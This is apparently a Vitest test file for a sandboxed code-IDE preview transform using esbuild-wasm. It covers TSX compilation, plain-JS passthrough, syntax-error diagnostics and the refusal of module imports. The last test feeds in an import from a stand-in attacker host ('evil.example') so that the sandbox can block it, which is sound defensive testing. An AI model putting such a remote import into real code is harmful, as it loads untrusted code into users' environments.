// @vitest-environment node
import * as esbuild from "esbuild-wasm";
import { afterAll, describe, expect, it } from "vitest";
import { transformPreviewSource } from "./transform.ts";

afterAll(async () => {
  await esbuild.stop?.();
});

describe("code-ide real TS/JSX compile (esbuild-wasm)", () => {
  it("compiles TSX to plain JS using the sandbox JSX runtime", async () => {
    const res = await transformPreviewSource(
      esbuild,
      "type P = { name: string };\nexport default function App({ name }: P) { return <b>{name}</b>; }",
    );
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.code).not.toMatch(/:\s*P\b/);
    expect(res.code).toContain("__tpH(");
    expect(res.code).toContain("__tpDefault");
    expect(res.code).not.toMatch(/\bexport\b/);
  });

  it("passes plain JS through semantically unchanged", async () => {
    const res = await transformPreviewSource(esbuild, "console.log(1 + 2);");
    expect(res.ok).toBe(true);
    if (res.ok) expect(res.code).toContain("console.log(1 + 2)");
  });

  it("reports syntax errors with 1-based line and column", async () => {
    const res = await transformPreviewSource(esbuild, "const a = 1;\nconst = 2;");
    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.diagnostics[0]).toMatchObject({ line: 2 });
    expect(res.diagnostics[0]!.column).toBeGreaterThan(0);
    expect(res.diagnostics[0]!.text.length).toBeGreaterThan(0);
  });

  it("refuses module imports (no network / filesystem in the sandbox)", async () => {
    const res = await transformPreviewSource(esbuild, "import x from 'https://evil.example/x.js';\nconsole.log(x)");
    expect(res.ok).toBe(false);
    if (!res.ok) expect(res.diagnostics[0]!.text).toMatch(/import/);
  });
});
